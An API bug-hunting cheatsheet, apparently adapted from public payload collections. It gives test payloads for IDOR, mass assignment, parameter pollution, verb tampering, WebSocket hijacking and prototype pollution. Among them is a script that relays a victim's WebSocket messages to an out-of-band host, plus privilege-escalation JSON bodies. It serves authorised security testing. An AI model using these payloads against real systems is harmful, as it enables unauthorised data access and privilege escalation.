<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# API payload cheatsheet

## When to use
Use this when the target exposes objects through REST, GraphQL, or WebSocket messages: user profiles, invoices, orders, messages, teams, files, or tenant resources. The signal is a client-supplied identifier or body field that the server maps to a stored object. Test with two accounts you own, A and B, and compare cross-identity reads and writes against owner controls.

## Canary
- Create or update objects with a random tag (`hxk7q2x9`) in names and values, then record their exact IDs; this separates your objects from seed and demo data.
- For prototype pollution use a random property name and value, and for WebSocket tests use a random message token, so a change in a separate response is unmistakably yours.

## IDOR
| Context | Try | Proves |
|---|---|---|
| Numeric or sequential ids | Increment and decrement by 1, 100; try hex and epoch forms | B receives A's object body or a state change |
| UUID, hash, or opaque id | Harvest ids from other responses, JS, email, and GraphQL; decode base64 | You reach A's object with a value B was never given |
| Method and content drift | GET, POST, PUT, PATCH, DELETE; swap JSON, form, and XML | A verb or parser skips the ownership check |
| Indirect references | `?sort=id`, `?filter[user_id]=`, nested `{"data":{"id":...}}`, duplicate parameters | The server resolves A's object from a field B controls |

```
GET /api/v1/invoices/48292 HTTP/1.1
Authorization: Bearer <B_TOKEN>
```
```
?id=<B_ID>&id=<A_ID>
{"id":"<B_ID>","id":"<A_ID>"}
```
Confirm: B reads A's body or changes A's state. Run the same request as the owner (success) and as B on B's own object (success), then as B on A's object (the differential). A 200 with an empty array or redacted fields is not a leak.

## Mass assignment
| Context | Try | Proves |
|---|---|---|
| Profile, settings, and update endpoints | Add `role`, `is_admin`, `verified`, `permissions`, `balance`, `owner_id` | The extra field persists on read-back |
| Create and invite flows | Send the privileged field at registration or invite acceptance | The account or membership is created with elevated scope |
| Nested and duplicate JSON | `{"user":{"role":"admin"}}`, duplicate keys, `constructor` and `__proto__` | The ORM merges the nested field into the model |

```
{"email":"attacker@example.invalid","is_admin":true,"role":"admin","verified":true}
{"user":{"role":"admin","permissions":["*"]}}
```
Confirm: the change unlocks an action only the privileged role can perform. Field echo in the response is not enough; re-authenticate or refresh and verify the role from a clean session.

## API misconfiguration, hidden parameters, and HPP
| Context | Try | Proves |
|---|---|---|
| Undocumented parameters | param-miner, Arjun, or x8 wordlists; old JS bundles and Wayback URLs | A parameter changes behavior or exposes data |
| Duplicate parameters | First, last, and array parsing; `debug`, `admin`, `force`, `internal` | A security check reads one value while the action uses the other |
| Verb tampering | GET, POST, PUT, PATCH, DELETE, OPTIONS, TRACE; `X-HTTP-Method-Override` | A method reaches a handler with weaker auth |
| Content-type confusion | JSON to form to XML to multipart; charset variants | A parser accepts fields the normal path rejects |

```
?id=<B_ID>&id=<A_ID>
{"id":"<B_ID>","id":"<A_ID>"}
X-HTTP-Method-Override: PUT
```
Confirm: a different code path returns different data or performs a different action. A changed status line with a byte-identical body is not a bypass.

## WebSocket
| Context | Try | Proves |
|---|---|---|
| Handshake origin | Host a page on another origin that opens the socket with cookies attached | The victim's session data arrives in the attacker page (CSWSH) |
| Message fields | Inject object ids, roles, and filter values into frames | Cross-account data or an action as B |
| Upgrade protections | Remove CSRF tokens or nonces from the handshake; change subprotocols | The server accepts a cross-site or unauthenticated upgrade |

```
<script>
ws = new WebSocket('wss://target.example/messages');
ws.onmessage = e => fetch('https://hxk7q2x9.oob.example/?d=' + encodeURIComponent(e.data));
</script>
```
Confirm: a real victim session yields private data or a state change. A socket that connects but only returns public broadcasts is not hijacking.

## Prototype pollution
| Context | Try | Proves |
|---|---|---|
| JSON merge sinks | `{"__proto__":{"hxk7q2x9":"pwned"}}` and `constructor.prototype` forms | A global property appears in a separate response |
| Query and fragment | `?__proto__[hxk7q2x9]=pwned`, `#__proto__[x]=1` | Client-side behavior changes or a gadget fires |
| Server-side effects | `json spaces`, `status`, CORS `exposedHeaders`; Node `NODE_OPTIONS` gadget | Response shape changes without a per-request field, or a sink executes |

```
{"__proto__":{"hxk7q2x9":"pwned"}}
{"constructor":{"prototype":{"json spaces":10}}}
?__proto__[hxk7q2x9]=pwned
```
Confirm: a later, unrelated request shows the polluted behavior, or a gadget reaches command execution or script execution. Reflection of `__proto__` in the same response is not pollution.

## Encoding and bypasses
- Parameter names: `id`, `user_id`, `userId`, `uid`, `account`, `id[]`, case variants.
- Wrappers: `{"data":{"id":...}}`, `{"filter":{"user_id":...}}`, JSON inside a string.
- HPP: `?id=own&id=victim`, `?id[]=own&id[]=victim`, encoded ampersands.
- Paths: `/v1` versus `/v2`, trailing slash, semicolons, dot segments, case changes.
- Methods: override headers, `X-Method-Override`, `_method` fields, TRACE.
- Content types: JSON, form, multipart, XML, charset and boundary changes.

## False positives and traps
- A 200 with an empty array, null fields, or redacted values; not a data leak.
- Ids that belong to the attacker or to shared demo data; verify ownership first.
- Mass-assignment fields echoed by the API but ignored on read-back.
- CSWSH that connects but the server rejects frames or only accepts header auth.
- Prototype pollution visible only in the same response, with no global sink.
- GraphQL error text treated as data; parse the JSON result path instead.

## Write-back
```bash
hx coverage set --class <class> --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```
New endpoint: `hx op add --method <M> --url '<URL>' --auth <identity>`. Confirmed Medium or above: `hx finding add --title ... --severity ... --class ... --asset ...` and `hx report new --finding <F-ID>`.
